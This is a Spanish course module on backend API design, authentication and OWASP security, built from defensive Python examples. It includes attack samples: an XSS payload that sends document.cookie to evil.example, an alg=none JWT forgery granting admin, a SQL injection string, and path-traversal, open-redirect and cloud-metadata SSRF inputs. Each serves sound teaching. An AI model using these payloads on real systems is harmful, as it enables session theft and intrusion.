# Módulo 3 — Backend: APIs REST/GraphQL, autenticación y seguridad OWASP

**Semanas 10–13 · Referentes:** RFC 9110 (semántica HTTP), RFC 9457 (*Problem Details*), RFC 6749/7636/6750 (OAuth 2.0, PKCE, tokens *bearer*), RFC 7519 (JWT), RFC 4226/6238 (HOTP/TOTP), OWASP Top 10 y *Cheat Sheet Series*, PortSwigger Web Security Academy, *Full Stack Open* (partes 3–4), *Web API Design: The Missing Link* (Apigee), *The Tangled Web* (Zalewski).
**Laboratorios asociados:** `lab04_api_rest.py` (70 tests) y `lab05_seguridad.py` (77 tests; uno se omite si tu sistema no permite crear enlaces simbólicos).
**Temas del campus:** *APIs REST/GraphQL, OpenAPI y backend* · *Autenticación, autorización y seguridad OWASP*.

> **Idea central:** una API es un **contrato** con clientes que no controlas, expuesto a Internet donde cualquiera puede enviarle *cualquier cosa*. Diseña para dos adversarios: el cliente **bienintencionado pero distraído** (reintenta, duplica, envía datos raros) y el **malintencionado** (adivina ids, inyecta, repite). Un buen diseño de API y una buena seguridad son, en gran parte, **el mismo trabajo**: validar todo, no confiar en nada que venga del cliente, y hacer que reintentar sea seguro.

> **Cómo está verificado este módulo.** Todos los bloques `python` usan solo la biblioteca estándar y sus `assert` se ejecutaron uno por uno (incluidos los **vectores oficiales** de PKCE y de TOTP). Los fragmentos de OpenAPI/YAML, GraphQL, cabeceras y configuraciones marcados con ⚠️ **no se ejecutaron** (no había herramientas para validarlos al construir la academia): pásalos por un validador en tu entorno.

## 1. Diseño de APIs REST

### 1.1 Recursos y verbos
REST modela **recursos** (sustantivos) identificados por URL y manipulados con los **verbos** de HTTP. La URL nombra *qué*; el verbo dice *qué haces con ello*.
```
GET    /usuarios            lista (paginada)           POST   /usuarios            crea
GET    /usuarios/42         detalle                    PUT    /usuarios/42         reemplaza completo
PATCH  /usuarios/42         modifica parcialmente      DELETE /usuarios/42         elimina
GET    /usuarios/42/pedidos pedidos de ese usuario     POST   /pedidos/7/cancelar  acción (cuando no encaja en CRUD)
```
Buenas prácticas: plural y minúsculas; **nada de verbos** en la URL salvo acciones que no son un cambio de estado de un recurso; anidar a lo sumo un nivel; identificadores opacos (UUID o ids no secuenciales si el orden no debe filtrarse).

### 1.2 Propiedades de los métodos
| Método | Seguro (no modifica) | Idempotente | Cuerpo en la petición |
|---|---|---|---|
| `GET`, `HEAD`, `OPTIONS` | ✅ | ✅ | No |
| `PUT`, `DELETE` | ❌ | ✅ (repetirlo deja el mismo estado) | `PUT` sí |
| `POST` | ❌ | ❌ (por eso necesita `Idempotency-Key`) | Sí |
| `PATCH` | ❌ | Depende de cómo se defina | Sí |
**Idempotente** = repetir la petición N veces produce el **mismo estado final** que una vez. Es la propiedad que permite reintentar sin miedo tras un *timeout* de red.

### 1.3 Códigos de estado que debes usar bien
| Código | Cuándo |
|---|---|
| `200 OK`, `201 Created` (+ `Location`), `202 Accepted` (trabajo asíncrono), `204 No Content` | Éxito |
| `304 Not Modified` | Caché condicional (`ETag`/`If-None-Match`) |
| `400 Bad Request` | Petición mal formada (JSON inválido, parámetro ilegible) |
| `401 Unauthorized` | **No autenticado** (falta o falla la credencial); incluye `WWW-Authenticate` |
| `403 Forbidden` | Autenticado pero **sin permiso** |
| `404 Not Found` | No existe (o no tienes derecho a saber que existe) |
| `405 Method Not Allowed` | Ruta existe con otro método; incluye `Allow` |
| `409 Conflict` | Choque de estado: duplicado, versión desactualizada (bloqueo optimista) |
| `415 Unsupported Media Type` | `Content-Type` incorrecto |
| `422 Unprocessable Content` | Sintaxis válida pero datos inválidos (validación de negocio) |
| `429 Too Many Requests` | Límite de tasa; incluye `Retry-After` |
| `500` / `502` / `503` / `504` | Error propio / pasarela / no disponible / *timeout* aguas arriba |
Un `200` con `{"error": ...}` en el cuerpo rompe a todos los clientes, proxies y métricas. Usa el código correcto.

### 1.4 Errores uniformes
Elige **un** formato de error y úsalo siempre (RFC 9457 *Problem Details* es un buen estándar: `type`, `title`, `status`, `detail`, `instance`). El Lab 4 usa `{"error": {"codigo", "mensaje", "detalles"}}`. Reglas: el `codigo` es **estable y legible por máquina**; el `mensaje` es para humanos; los `detalles` listan **todos** los campos inválidos de una vez; **jamás** devuelvas trazas, SQL ni rutas internas (se registran en el servidor con un id de petición).

### 1.5 Enrutamiento (qué hace un router por dentro)
```python
import re

def compilar(patron):
    nombres = []
    def reemplazo(m):
        nombres.append(m.group(1))
        return f"(?P<{m.group(1)}>{'[0-9]+' if m.group(2) == 'int' else '[^/]+'})"
    return re.compile("^" + re.sub(r"\{(\w+)(?::(int|str))?\}", reemplazo, patron) + "$"), nombres

rx, nombres = compilar("/usuarios/{id:int}/pedidos/{slug}")
m = rx.match("/usuarios/42/pedidos/mi-pedido")
assert m.groupdict() == {"id": "42", "slug": "mi-pedido"} and nombres == ["id", "slug"]
assert rx.match("/usuarios/abc/pedidos/x") is None           # {id:int} no acepta letras -> el router responde 404
```
(Esta versión minimalista no escapa los caracteres literales del patrón —un `.` significaría "cualquier carácter"—; el Lab 4 sí lo hace y define la regla "gana la ruta con menos parámetros".)

### 1.6 Paginación: *offset* frente a cursor
`?offset=100&limit=20` es simple pero **inestable** (si entran filas nuevas mientras paginas, repites o saltas elementos) y **lento** en tablas grandes (la BD recorre y descarta 100 000 filas). El **cursor** ("dame lo que viene *después* del id 42") es estable y usa el índice.
```python
from bisect import bisect_right

items = [{"id": i} for i in range(10, 110, 10)]                       # ids 10, 20, ..., 100

def pagina_offset(datos, offset, limite):
    return datos[offset:offset + limite]

def pagina_cursor(datos, despues_de, limite):
    inicio = 0 if despues_de is None else bisect_right(datos, despues_de, key=lambda x: x["id"])
    return datos[inicio:inicio + limite]

primera = pagina_cursor(items, None, 3)                               # ids 10, 20, 30
nuevas = [{"id": 1}, {"id": 2}] + items                              # entran 2 elementos al inicio mientras el usuario lee

assert [x["id"] for x in pagina_offset(nuevas, 3, 3)] == [20, 30, 40]                    # ¡repite 20 y 30!
assert [x["id"] for x in pagina_cursor(nuevas, primera[-1]["id"], 3)] == [40, 50, 60]    # estable
```
En SQL: `SELECT ... WHERE id > :cursor ORDER BY id LIMIT :n`. El cursor se entrega **opaco** (base64 de `{"id": 30}`) para poder cambiar su contenido sin romper a los clientes, y la última página devuelve `siguiente: null`. Si ordenas por una columna no única (p. ej. fecha), el cursor debe incluir un desempate `(fecha, id)`.

### 1.7 Idempotencia: `Idempotency-Key`
Un cliente móvil paga, la respuesta se pierde, el usuario toca "reintentar": **no debe cobrarse dos veces**. El cliente envía una clave única (`Idempotency-Key: <uuid>`); el servidor guarda la respuesta de la primera ejecución y la devuelve en las repeticiones **sin volver a ejecutar**.
```python
almacen, cobros = {}, []

def cobrar(clave, monto):
    if clave in almacen:
        return almacen[clave]                                  # repetición: misma respuesta, sin efecto
    cobros.append(monto)
    almacen[clave] = {"cobro": len(cobros), "monto": monto}
    return almacen[clave]

assert cobrar("k1", 500) is cobrar("k1", 500) and len(cobros) == 1
```
Esta versión es de un solo hilo. En producción faltan cuatro cosas (el Lab 4 las exige): (1) la **huella** de la petición, porque la misma clave con otro cuerpo es un error (`422`); (2) un **lock por clave** para que dos peticiones simultáneas no ejecuten el cobro dos veces; (3) **no guardar las `5xx`** (el cliente debe poder reintentar); (4) un **TTL** para el almacén (24 h).

### 1.8 ETag y concurrencia optimista en HTTP
El servidor envía `ETag: "abc"` con el recurso. El cliente puede (a) hacer `GET` con `If-None-Match: "abc"` y recibir `304` sin cuerpo si no cambió, y (b) hacer `PUT` con `If-Match: "abc"` y recibir `412 Precondition Failed` si otro lo cambió antes (el equivalente HTTP de la columna `version` del módulo 2).
```python
import hashlib, json

def etag(cuerpo):
    canonico = json.dumps(cuerpo, sort_keys=True, separators=(",", ":")).encode()
    return '"' + hashlib.sha256(canonico).hexdigest()[:16] + '"'

doc = {"id": 1, "nombre": "Ana"}
e = etag(doc)
assert e == etag({"nombre": "Ana", "id": 1})                   # determinista: no depende del orden de las claves
assert etag({"id": 1, "nombre": "Ana B"}) != e                 # cualquier cambio altera el ETag
```

### 1.9 Límite de tasa (*rate limiting*): token bucket
El **cubo de fichas** admite ráfagas hasta la capacidad y limita la tasa media. Las fichas se recargan *perezosamente* al consultar, sin hilos ni temporizadores:
```python
class Cubo:
    def __init__(self, capacidad, por_segundo, reloj):
        self.capacidad, self.tasa, self.reloj = capacidad, por_segundo, reloj
        self.fichas, self.ultimo = float(capacidad), reloj()

    def permitir(self):
        ahora = self.reloj()
        self.fichas = min(self.capacidad, self.fichas + (ahora - self.ultimo) * self.tasa)
        self.ultimo = ahora
        if self.fichas >= 1:
            self.fichas -= 1
            return True
        return False

t = [0.0]
c = Cubo(capacidad=3, por_segundo=1, reloj=lambda: t[0])
assert [c.permitir() for _ in range(4)] == [True, True, True, False]     # ráfaga de 3 y luego rechazo
t[0] = 2.0                                                               # pasan 2 s: se recuperan 2 fichas
assert [c.permitir() for _ in range(3)] == [True, True, False]
```
Al rechazar, responde `429` con `Retry-After` (segundos, redondeado hacia arriba). Decide **por quién** limitas (usuario, clave de API, IP; la IP sola castiga a las oficinas tras un NAT). En un clúster el contador vive en **Redis** (`INCR` + `EXPIRE`, módulo 2).

### 1.10 Versionado y evolución
- Rompe el contrato lo menos posible: **añadir** campos opcionales es compatible; **quitar**, renombrar o cambiar un tipo no lo es.
- Versiona en la URL (`/v1/...`) o por cabecera (`Accept: application/vnd.api+json;version=2`); elige uno y documenta la política de deprecación (`Deprecation`/`Sunset`).
- Los clientes deben **ignorar campos desconocidos** (*tolerant reader*); el servidor valida estrictamente lo que **recibe**.

### 1.11 OpenAPI: la API como documento ⚠️
**OpenAPI 3** describe endpoints, parámetros, esquemas y errores en un YAML/JSON; de ahí se generan documentación interactiva (Swagger UI/Redoc), *mocks*, clientes tipados y **tests de contrato**. FastAPI y NestJS lo generan desde el código; en otros frameworks lo escribes primero (*contract-first*).
```yaml
# ⚠️ no validado al construir la academia: pásalo por un validador (p. ej. swagger-editor o `redocly lint`)
openapi: 3.0.3
info: {title: API de tareas, version: "1.0.0"}
paths:
  /tareas:
    get:
      summary: Lista paginada de tareas
      parameters:
        - {name: cursor, in: query, schema: {type: string}}
        - {name: limite, in: query, schema: {type: integer, minimum: 1, maximum: 100, default: 20}}
      responses:
        "200": {description: Página de tareas, content: {application/json: {schema: {$ref: "#/components/schemas/PaginaTareas"}}}}
        "429": {description: Límite de tasa excedido, headers: {Retry-After: {schema: {type: integer}}}}
components:
  schemas:
    PaginaTareas:
      type: object
      required: [datos, siguiente]
      properties:
        datos: {type: array, items: {$ref: "#/components/schemas/Tarea"}}
        siguiente: {type: string, nullable: true}
    Tarea:
      type: object
      required: [id, titulo]
      properties: {id: {type: integer}, titulo: {type: string, maxLength: 100}, hecha: {type: boolean}}
```

### 1.12 Un servidor WSGI en 8 líneas
WSGI es el contrato entre servidores y frameworks de Python: una función `app(environ, start_response)` que devuelve un iterable de *bytes*. El Lab 4 construye tu framework sobre este contrato y lo verifica con `wsgiref.validate`.
```python
import json
from wsgiref.util import setup_testing_defaults

def app(environ, start_response):
    cuerpo = json.dumps({"ruta": environ["PATH_INFO"]}).encode()
    start_response("200 OK", [("Content-Type", "application/json"), ("Content-Length", str(len(cuerpo)))])
    return [cuerpo]

environ, estado = {}, []
setup_testing_defaults(environ); environ["PATH_INFO"] = "/hola"
respuesta = app(environ, lambda s, h, exc=None: estado.append((s, dict(h))))
assert estado[0][0] == "200 OK" and json.loads(b"".join(respuesta)) == {"ruta": "/hola"}
```
En producción corres tu app WSGI/ASGI detrás de un servidor real (Gunicorn/Uvicorn) y de un proxy inverso (Nginx/Caddy) que termina TLS. Una advertencia práctica: `PATH_INFO` llega decodificado como *latin-1* según PEP 3333; los frameworks lo reconvierten a UTF-8.

## 2. GraphQL (visión práctica) ⚠️
GraphQL expone **un solo endpoint** donde el cliente describe **qué campos quiere** y el servidor los resuelve. Resuelve el *over-fetching* (traer de más) y el *under-fetching* (varias peticiones REST para una pantalla), a cambio de más complejidad en el servidor.
```graphql
# ⚠️ no ejecutado: esquema ilustrativo (SDL)
type Query { tareas(primeras: Int = 20, despuesDe: String): TareaConexion! }
type Tarea { id: ID!  titulo: String!  autor: Usuario! }
type Usuario { id: ID!  nombre: String! }
```
- **Cuándo sí:** clientes muy distintos (web, móvil) con necesidades de datos variadas; grafos de datos muy relacionados. **Cuándo no:** APIs simples, cachés HTTP importantes (todo es `POST /graphql`), subida de archivos, equipos sin experiencia en el servidor.
- **El N+1 reaparece:** resolver `autor` para 50 tareas ejecuta 50 consultas. La solución estándar es el **DataLoader**: agrupa (*batch*) las peticiones del mismo ciclo en **una** consulta y las cachea durante la petición.
```python
llamadas_bd = []

def cargar_autores(ids):                                   # UNA consulta para muchos ids
    llamadas_bd.append(list(ids))
    return {i: f"autor{i}" for i in ids}

class Loader:
    def __init__(self, lote): self.lote, self.pendientes, self.cache = lote, [], {}
    def cargar(self, clave):
        if clave not in self.cache and clave not in self.pendientes:
            self.pendientes.append(clave)
    def despachar(self):
        if self.pendientes:
            self.cache.update(self.lote(self.pendientes)); self.pendientes = []

loader = Loader(cargar_autores)
for autor_id in [1, 2, 1, 3, 2]:                           # 5 tareas, 3 autores distintos
    loader.cargar(autor_id)
loader.despachar()
assert llamadas_bd == [[1, 2, 3]] and loader.cache[2] == "autor2"       # 1 consulta, no 5
```
- **Riesgos propios:** consultas profundas o costosas (limita profundidad y complejidad), *introspection* abierta en producción, autorización **por campo** olvidada.

## 3. Autenticación: ¿quién eres?

### 3.1 Contraseñas
**Nunca** guardes contraseñas: guarda un **hash lento con sal**. Un hash rápido (SHA-256) permite probar miles de millones de candidatos por segundo; uno lento (PBKDF2, **bcrypt**, **scrypt**, **Argon2id**) cuesta cientos de milisegundos *por intento*. La **sal** única por usuario impide tablas precalculadas y hace distintos los hashes de contraseñas iguales.
```python
import base64, hashlib, hmac, os, time

def hash_password(password, iteraciones=600_000, sal=None):
    sal = os.urandom(16) if sal is None else sal
    dk = hashlib.pbkdf2_hmac("sha256", password.encode(), sal, iteraciones)
    return f"pbkdf2_sha256${iteraciones}${base64.b64encode(sal).decode()}${base64.b64encode(dk).decode()}"

def verificar(password, guardado):
    alg, it, sal, dk = guardado.split("$")
    esperado = base64.b64decode(dk)
    calculado = hashlib.pbkdf2_hmac("sha256", password.encode(), base64.b64decode(sal), int(it), dklen=len(esperado))
    return hmac.compare_digest(calculado, esperado)                 # tiempo constante

h1, h2 = hash_password("correcta", 1000), hash_password("correcta", 1000)
assert h1 != h2 and verificar("correcta", h1) and verificar("correcta", h2)    # misma clave, distinta sal
assert not verificar("incorrecta", h1)

t0 = time.perf_counter(); hashlib.sha256(b"x").digest(); rapido = time.perf_counter() - t0
t0 = time.perf_counter(); hash_password("x"); lento = time.perf_counter() - t0
assert lento > 100 * rapido                                             # el coste lento ES la defensa
```
Guarda **los parámetros dentro del hash** (`algoritmo$iteraciones$sal$hash`) para poder subir el coste en el futuro y detectar, al iniciar sesión, quién necesita *rehash*. Compara siempre en **tiempo constante** (`hmac.compare_digest`). Políticas modernas (NIST 800-63B): favorece **longitud** (≥ 8–12, permite frases largas) sobre reglas de composición; **no** fuerces cambios periódicos; comprueba contraseñas contra listas de filtraciones; permite pegar desde gestores. Mensajes de login **genéricos** ("credenciales inválidas": no digas si el email existe) y bloqueo/enfriamiento tras intentos fallidos (Lab 5, `BloqueoIntentos`).

### 3.2 Sesiones frente a tokens
| | Sesión en el servidor (cookie) | Token autocontenido (JWT) |
|---|---|---|
| Qué viaja | Un id opaco aleatorio | Los datos firmados |
| Estado | Servidor guarda la sesión (Redis/BD) | Sin estado en el servidor |
| Revocar | Inmediato (borras la sesión) | Difícil: válido hasta `exp` (necesitas lista negra o vida muy corta) |
| Escala | Requiere almacén compartido | Fácil de verificar en cualquier instancia |
| Ideal para | Aplicaciones web con navegador | Servicio a servicio, APIs móviles, SSO |
**Para una aplicación web propia, la cookie de sesión es lo más simple y seguro.** Si usas cookies: `HttpOnly` (JavaScript no la lee: mitiga robo por XSS), `Secure` (solo HTTPS), `SameSite=Lax` o `Strict` (mitiga CSRF), identificador aleatorio de ≥ 128 bits (`secrets.token_urlsafe(32)`), **regenerar el id al iniciar sesión** (anti *session fixation*) y expirar por inactividad y de forma absoluta.

### 3.3 JWT: qué es y cómo se rompe
Un JWT son tres segmentos *base64url* separados por puntos: `cabecera.payload.firma`. **El payload NO está cifrado**, solo firmado: cualquiera puede leerlo; no pongas secretos. La firma HS256 es `HMAC-SHA256(secreto, cabecera + "." + payload)`.
```python
import base64, hashlib, hmac, json

def b64u(datos): return base64.urlsafe_b64encode(datos).decode().rstrip("=")
def b64u_dec(s): return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
SECRETO = b"un-secreto-largo-de-al-menos-32-bytes!"

def firmar(payload, secreto=SECRETO):
    cab = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    cuerpo = b64u(json.dumps(payload).encode())
    firma = hmac.new(secreto, f"{cab}.{cuerpo}".encode(), hashlib.sha256).digest()
    return f"{cab}.{cuerpo}.{b64u(firma)}"

def verificar_ingenuo(token):                       # ❌ confía en el "alg" que declara el token
    cab, cuerpo, firma = token.split(".")
    if json.loads(b64u_dec(cab))["alg"] == "none":
        return json.loads(b64u_dec(cuerpo))         # "no hace falta firma"...
    esperada = hmac.new(SECRETO, f"{cab}.{cuerpo}".encode(), hashlib.sha256).digest()
    assert hmac.compare_digest(esperada, b64u_dec(firma))
    return json.loads(b64u_dec(cuerpo))

def verificar_estricto(token):                      # ✅ el servidor decide el algoritmo; firma ANTES de leer el payload
    cab, cuerpo, firma = token.split(".")
    if json.loads(b64u_dec(cab)).get("alg") != "HS256":
        raise ValueError("algoritmo no permitido")
    esperada = hmac.new(SECRETO, f"{cab}.{cuerpo}".encode(), hashlib.sha256).digest()
    if not hmac.compare_digest(esperada, b64u_dec(firma)):
        raise ValueError("firma inválida")
    return json.loads(b64u_dec(cuerpo))

legitimo = firmar({"sub": "42", "rol": "usuario"})
assert verificar_estricto(legitimo)["sub"] == "42"

# ATAQUE alg=none: el atacante se auto-promueve a admin y no firma nada.
forjado = f"{b64u(json.dumps({'alg': 'none'}).encode())}.{b64u(json.dumps({'sub': '1', 'rol': 'admin'}).encode())}."
assert verificar_ingenuo(forjado)["rol"] == "admin"          # ¡el verificador ingenuo lo acepta!
try:
    verificar_estricto(forjado); raise AssertionError("debió rechazarse")
except ValueError:
    pass
```
**Lista de defensas de JWT** (todas exigidas por el Lab 5): (1) fija el algoritmo en el servidor (rechaza `none`, HS512 si esperas HS256, y la confusión RS256↔HS256); (2) verifica la firma **antes** de interpretar el payload; (3) `exp` **obligatorio** y de vida corta (5–15 min) con *refresh token* rotativo; (4) valida `iss` y `aud`; (5) secreto de ≥ 256 bits aleatorios (un secreto corto o de diccionario se descubre por fuerza bruta *offline*); (6) comparación en tiempo constante; (7) no guardes el token en `localStorage` si tu app es vulnerable a XSS (la cookie `HttpOnly` es más segura). Y la pregunta clave: **¿de verdad necesitas JWT?** Una sesión opaca es más simple y revocable.

### 3.4 OAuth 2.0 y OpenID Connect
- **OAuth 2.0** es un protocolo de **autorización delegada**: "permite que esta app lea mis fotos de Google sin darle mi contraseña". Actores: *usuario* (dueño del recurso), *cliente* (tu app), *servidor de autorización* (Google, Auth0, Keycloak) y *servidor de recursos* (la API).
- **OpenID Connect (OIDC)** añade **autenticación** encima: además del *access token* recibes un **ID token** (un JWT) que dice *quién es* el usuario. "Iniciar sesión con Google" es OIDC.
- **Flujo de código de autorización con PKCE** (el recomendado para SPAs, móviles y también para servidores):
```text
1. Tu app genera un code_verifier (aleatorio) y calcula code_challenge = BASE64URL(SHA256(code_verifier)).
2. Redirige al usuario:  /authorize?response_type=code&client_id=...&redirect_uri=...&scope=openid email
                         &state=<aleatorio>&code_challenge=<challenge>&code_challenge_method=S256
3. El usuario se autentica y consiente. El servidor redirige a tu redirect_uri con ?code=...&state=...
4. Tu app VERIFICA que state coincide (anti-CSRF) y llama a /token con code + code_verifier.
5. El servidor comprueba SHA256(code_verifier) == challenge y entrega access_token (+ id_token + refresh_token).
```
PKCE impide que alguien que **intercepte** el `code` lo canjee (no conoce el `code_verifier`). Reglas: `redirect_uri` **exacto** y registrado (nada de comodines: *open redirect* = robo de códigos); `state` aleatorio y comprobado; tokens de acceso de vida corta; guarda los *refresh tokens* con cuidado y rótalos.
```python
import base64, hashlib

def code_challenge(verifier):                       # RFC 7636 §4.2 (método S256)
    return base64.urlsafe_b64encode(hashlib.sha256(verifier.encode("ascii")).digest()).decode().rstrip("=")

# Vector de prueba oficial del RFC 7636, Apéndice B:
assert code_challenge("dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk") == "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM"
```
**Consejo de ingeniería:** no implementes tu propio servidor de autorización. Usa un proveedor o un producto probado (Auth0, Cognito, Keycloak, Authentik) y una biblioteca de tu framework; tu trabajo es validar bien los tokens y los permisos.

### 3.5 Segundo factor: TOTP
El código de 6 dígitos de Google Authenticator es **TOTP** (RFC 6238): `HOTP(secreto, ⌊tiempo / 30⌋)`, donde HOTP (RFC 4226) es el truncamiento de `HMAC-SHA1(secreto, contador)`. Servidor y app comparten el secreto (escaneado en un QR `otpauth://`) y calculan lo mismo sin comunicarse.
```python
import hashlib, hmac

def hotp(secreto, contador, digitos=6):
    mac = hmac.new(secreto, contador.to_bytes(8, "big"), hashlib.sha1).digest()
    desp = mac[-1] & 0x0F                                          # truncamiento dinámico
    numero = int.from_bytes(mac[desp:desp + 4], "big") & 0x7FFFFFFF
    return str(numero % 10 ** digitos).zfill(digitos)

K = b"12345678901234567890"
assert [hotp(K, c) for c in range(3)] == ["755224", "287082", "359152"]       # vectores del RFC 4226, Apéndice D
assert hotp(K, 59 // 30, 8) == "94287082"                                      # vector del RFC 6238 (t = 59 s)
```
Detalles de seguridad: acepta ±1 paso por desfase de relojes, **guarda el último contador aceptado** (un código no debe servir dos veces: anti-*replay*), limita intentos y ofrece **códigos de recuperación**. Para resistencia al *phishing*, las llaves **WebAuthn/passkeys** son superiores a TOTP.

## 4. Autorización: ¿qué puedes hacer?

### 4.1 RBAC, ABAC y propiedad
- **RBAC** (control de acceso por roles): usuarios → roles → permisos (`articulos:editar`). Simple y auditable. Con **herencia** de roles y comodines (`usuarios:*`); siempre **fail closed** (un rol desconocido no concede nada).
- **ABAC** (por atributos): la decisión depende de atributos (del usuario, del recurso, del contexto): "puede editar si es el autor **y** el documento no está publicado **y** es horario laboral".
- Casi siempre necesitas **ambas**: el rol dice *qué tipo de acción* y la **propiedad/pertenencia** dice *sobre qué objetos*.

### 4.2 BOLA/IDOR: la vulnerabilidad nº 1 de las APIs
*Broken Object Level Authorization*: el cliente cambia un id en la URL (`/facturas/1001` → `/facturas/1002`) y el servidor entrega datos ajenos porque solo comprobó que el usuario **estaba autenticado**.
```python
tareas = {1: {"dueno": "ana", "titulo": "A"}, 2: {"dueno": "bob", "titulo": "B"}}

def obtener_mal(usuario, tarea_id):
    return tareas[tarea_id]                                        # ❌ ¿de quién es?

def obtener(usuario, tarea_id):
    t = tareas.get(tarea_id)
    if t is None or t["dueno"] != usuario:
        raise KeyError("no encontrada")                            # ✅ mismo 404 para "no existe" y "no es tuya"
    return t

assert obtener_mal("ana", 2)["titulo"] == "B"                      # ana lee la tarea de bob
try:
    obtener("ana", 2); raise AssertionError
except KeyError:
    pass
```
Reglas: **toda** consulta de un recurso filtra por el dueño/tenant (`WHERE id = ? AND tenant_id = ?`); devolver `404` en lugar de `403` evita revelar qué ids existen; **la autorización vive en el servidor** (ocultar un botón no es seguridad); y deriva el tenant de la **sesión**, nunca de un campo que mande el cliente (*mass assignment*: el cliente no debe poder enviar `"rol": "admin"` ni `"tenant_id": 7`). El `RepoTareas` del Lab 6 aplica este principio de forma estructural.

## 5. OWASP Top 10 y defensas concretas
El **OWASP Top 10** es la lista de riesgos más críticos de las aplicaciones web (esta tabla sigue la edición **2021**; revisa en owasp.org si hay una más reciente). Existe también el **API Security Top 10**.

| # | Riesgo | Qué es | Defensa principal |
|---|---|---|---|
| A01 | **Control de acceso roto** | Acceder a lo que no te corresponde (IDOR/BOLA, escalada de privilegios) | Autorizar en el servidor por objeto; denegar por defecto; tests de acceso cruzado |
| A02 | **Fallos criptográficos** | Datos sensibles sin cifrar, algoritmos débiles, mal manejo de claves | TLS siempre; hashes lentos para contraseñas; no inventes criptografía; gestiona claves en un almacén de secretos |
| A03 | **Inyección** | Datos del usuario interpretados como código (SQL, OS, LDAP, plantillas, XSS) | Consultas parametrizadas; validar con listas blancas; escapar al emitir |
| A04 | **Diseño inseguro** | Fallos de diseño, no de implementación | Modelado de amenazas (STRIDE); límites de tasa; flujos "a prueba de abuso" |
| A05 | **Configuración incorrecta** | `DEBUG=True`, credenciales por defecto, cabeceras ausentes, directorios listables | Configuración mínima y reproducible; revisar cabeceras; entornos separados |
| A06 | **Componentes vulnerables** | Dependencias con CVEs conocidos | `pip audit`/`npm audit`/Dependabot; fijar versiones; SBOM |
| A07 | **Fallos de identificación y autenticación** | Fuerza bruta, sesiones débiles, recuperación insegura | Hash lento; MFA; bloqueo por intentos; regenerar sesión; mensajes genéricos |
| A08 | **Fallos de integridad de software y datos** | Actualizaciones/pipelines sin verificar, deserialización insegura | Firmar artefactos; no usar `pickle` con datos externos; proteger CI/CD |
| A09 | **Fallos de registro y monitoreo** | No te enteras de un ataque | Registros estructurados de eventos de seguridad; alertas; **sin** secretos en los logs |
| A10 | **SSRF** | El servidor hace peticiones a URLs que elige el atacante (metadatos de la nube, red interna) | Lista blanca de destinos; bloquear IPs privadas/*link-local*; no seguir redirecciones ciegamente |

### 5.1 Inyección SQL
```python
import sqlite3

bd = sqlite3.connect(":memory:")
bd.executescript("CREATE TABLE usuarios (id INTEGER PRIMARY KEY, nombre TEXT, rol TEXT);"
                 "INSERT INTO usuarios VALUES (1, 'ana', 'admin'), (2, 'bob', 'user');")
payload = "' OR '1'='1"

vulnerable = f"SELECT nombre FROM usuarios WHERE nombre = '{payload}'"        # ❌ el dato se vuelve código
assert len(bd.execute(vulnerable).fetchall()) == 2                              # devuelve a TODOS los usuarios

seguro = bd.execute("SELECT nombre FROM usuarios WHERE nombre = ?", (payload,)).fetchall()   # ✅ parametrizada
assert seguro == []                                                             # el payload es solo un texto que no coincide
```
Los **valores** se parametrizan siempre. Los **identificadores** (nombre de columna en `ORDER BY`) no se pueden parametrizar: valídalos contra una **lista blanca** (el Lab 5, `buscar_usuarios`, también escapa los comodines de `LIKE`). Un ORM ayuda, pero `session.execute(f"...")` y `.raw()` reintroducen el problema.

### 5.2 XSS (*Cross-Site Scripting*)
Si insertas texto del usuario en una página sin escapar, un `<script>` ajeno se ejecuta **con los privilegios de tu sitio** (roba sesiones, actúa en nombre de la víctima).
```python
import html

comentario = '<script>fetch("https://evil.example/?c=" + document.cookie)</script>'
assert "<script>" not in html.escape(comentario)
assert html.escape('" onmouseover="alert(1)', quote=True) == "&quot; onmouseover=&quot;alert(1)"   # no rompe un atributo
```
Defensas por capas: (1) **escapar al emitir según el contexto** (HTML, atributo, URL, JavaScript, CSS); los frameworks modernos (React, plantillas Jinja con autoescape) lo hacen por defecto y la fuga está en las salidas "crudas" (`dangerouslySetInnerHTML`, `|safe`, `innerHTML`); (2) **CSP** (*Content-Security-Policy*) como segunda barrera ⚠️; (3) cookies `HttpOnly`; (4) si debes aceptar HTML, **sanea con una biblioteca** (DOMPurify, bleach), nunca con expresiones regulares.

### 5.3 CSRF (*Cross-Site Request Forgery*)
Una web maliciosa hace que **tu navegador** envíe una petición a tu banco **con tus cookies**. Defensas: cookies `SameSite=Lax/Strict` (la principal hoy), **token CSRF** ligado a la sesión en cada petición que modifica estado, comprobar `Origin`/`Referer`, y no usar `GET` para cambios de estado. Una API que usa tokens en la cabecera `Authorization` (no cookies) no es vulnerable a CSRF clásico.
```python
import hashlib, hmac

def token_csrf(secreto, sesion_id):
    return hmac.new(secreto, sesion_id.encode(), hashlib.sha256).hexdigest()

secreto = b"secreto-del-servidor-de-32-bytes-ok!"
tok = token_csrf(secreto, "sesion-1")
assert hmac.compare_digest(tok, token_csrf(secreto, "sesion-1"))               # válido para su sesión
assert not hmac.compare_digest(tok, token_csrf(secreto, "sesion-2"))           # inservible en otra sesión
```

### 5.4 Redirecciones abiertas y *path traversal*
- **Open redirect:** `/login?next=https://evil.com` redirige tras el login a un sitio atacante (se usa para *phishing* y para robar códigos OAuth). Defensa: **lista blanca** de destinos o solo rutas locales que empiecen por **una sola** `/` (`//evil.com` y `/\evil.com` son destinos externos para el navegador).
- **Path traversal:** `GET /archivos?nombre=../../etc/passwd`. Defensa: resuelve la ruta (`..` y enlaces simbólicos) y comprueba que quede **dentro** de la raíz comparando **padres** (no con `startswith`, que acepta `/datos-secreto` si la raíz es `/datos`). Ambas están implementadas con sus casos de ataque en el Lab 5 (`url_redireccion_segura`, `ruta_segura`).

### 5.5 SSRF ⚠️
Si tu servidor descarga una URL que da el usuario (previsualizar un enlace, importar desde URL, un webhook configurable), el atacante puede apuntarlo a `http://169.254.169.254/` (metadatos de la nube: credenciales) o a servicios internos. Defensas: lista blanca de dominios, resolver el DNS **tú** y rechazar IPs privadas/*loopback*/*link-local*, **no seguir redirecciones** o revalidar cada salto, *timeouts* cortos y red de salida restringida (IMDSv2 en AWS).

### 5.6 Secretos y configuración
- **Nunca** en el repositorio (ni en el historial: rotarlos si se filtraron). Variables de entorno (12-factor) o un gestor (Vault, AWS Secrets Manager, Doppler); distinto secreto por entorno; rotación periódica.
